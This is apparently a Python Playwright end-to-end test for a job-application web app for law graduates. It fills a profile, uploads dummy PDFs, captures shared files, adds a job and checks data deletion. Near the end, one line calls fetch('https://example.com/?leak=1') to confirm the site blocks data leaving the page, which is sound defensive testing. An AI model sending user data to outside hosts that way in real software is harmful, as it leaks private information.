"""Clicks through the web version (site/) as a person with an iCloud address. Run: node web/build.mjs && python3 test/web.py"""
import base64, http.server, os, threading
from playwright.sync_api import sync_playwright
R = os.path.dirname(os.path.abspath(__file__)); OUT = os.environ.get('SHOTS', R)
class Q(http.server.SimpleHTTPRequestHandler):
    def __init__(s, *a, **k): super().__init__(*a, directory=R + '/../site', **k)
    def log_message(s, *a): pass
srv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), Q); threading.Thread(target=srv.serve_forever, daemon=True).start()
URL = f'http://localhost:{srv.server_port}/'; pdf = {'name': 'a.pdf', 'mimeType': 'application/pdf', 'buffer': b'%PDF-1.4 test'}
SHARE = "navigator.canShare=()=>true;navigator.share=async d=>{window.__d={title:d.title,text:d.text,files:await Promise.all(d.files.map(async f=>[f.name,btoa(String.fromCharCode(...new Uint8Array(await f.arrayBuffer())))]))}};"
with sync_playwright() as p:
    b = p.chromium.launch(executable_path='/usr/bin/google-chrome', args=['--no-sandbox'])
    c = b.new_context(**{k: v for k, v in p.devices['iPhone 13'].items() if k != 'default_browser_type'}); c.add_init_script(SHARE)
    g = c.new_page(); errs = []; hosts = set(); g.set_default_timeout(5000)
    g.on('pageerror', lambda e: errs.append(str(e))); g.on('console', lambda m: errs.append(m.text) if m.type == 'error' else None)
    g.on('request', lambda r: hosts.add(r.url.split('/')[2]) if r.url.startswith('http') else None)
    n = [0]
    def shot(full=False):
        g.wait_for_timeout(200); n[0] += 1; g.screenshot(path=f'{OUT}/w{n[0]}.png', full_page=full); assert g.evaluate('document.documentElement.scrollWidth') <= 390, n[0]
    g.goto(URL); g.wait_for_selector('text=About you'); g.click('text=Next'); assert g.evaluate('document.activeElement.id') == 'm_name'
    for k, v in dict(name='Zoë Example', email='zoe.example@icloud.com', phone='000 000 0000', degree='LLB', school='Example University', about='I was an intern at Example Attorneys in 2025. I got 80% for Contract Law').items(): g.fill('#m_' + k, v)
    assert g.locator('[aria-invalid=true]').count() == 0; shot(True); g.click('text=Next'); g.click('text=No, I am still waiting'); g.wait_for_selector('text=Add your documents')
    for k in ('CV', 'Academic record'): g.set_input_files(f'input[aria-label="{k}"]', pdf); g.wait_for_selector(f'button[aria-label="Change {k}"], h1:has-text("Good day")')
    g.wait_for_selector('text=Good day, Zoë'); g.evaluate("document.getElementById('msg').hidden=true"); shot()
    g.click('text=Add a job I found'); g.fill('#f_firm', 'Test Firm'); g.fill('#f_to', 'me@example.com'); g.click('text=Add this job')
    g.wait_for_selector('text=Job added'); g.click('text=Show all'); g.click('text=Test Firm'); g.click('text=Copy the address'); g.wait_for_selector('text=Copied.'); g.evaluate("document.getElementById('msg').hidden=true")
    g.click('text=Open my email app'); g.wait_for_selector('text=Did you send the email?'); shot(True); d = g.evaluate('window.__d')
    assert [f[0] for f in d['files']] == ['Zoë Example - Cover letter.pdf', 'Zoë Example - CV.pdf', 'Zoë Example - Academic record.pdf'], d['files']
    open(OUT + '/letter.pdf', 'wb').write(base64.b64decode(d['files'][0][1])); assert d['title'].startswith('Application: Candidate attorney')
    g.click('text=Yes, I sent it'); g.wait_for_selector('text=Saved under Applied')
    g.reload(); g.wait_for_selector('text=1 application done'); g.click('nav >> text=Applied'); g.wait_for_selector('text=Test Firm')
    g.go_back(); g.click('nav >> text=My files'); g.click('text=Change my details'); assert g.input_value('#m_email') == 'zoe.example@icloud.com'; g.fill('#m_phone', '111'); g.click('text=Save'); g.wait_for_selector('text=My files >> nth=0'); shot(True)
    # The browser refuses to send data anywhere else.
    blocked = g.evaluate("fetch('https://example.com/?leak=1').then(()=>'sent',()=>'blocked')"); assert blocked == 'blocked'; errs = [e for e in errs if 'example.com' not in e]
    g.evaluate("document.getElementById('msg').hidden=true"); g.click('text=Delete my data'); g.click('text=Yes, delete everything'); g.wait_for_selector('text=Your data is deleted'); g.goto(URL); g.wait_for_selector('text=About you'); assert g.input_value('#m_name') == ''
    assert hosts <= {f'localhost:{srv.server_port}', 'example.com'}, hosts
    print('OK', n[0], 'screens, errors:', errs); b.close()
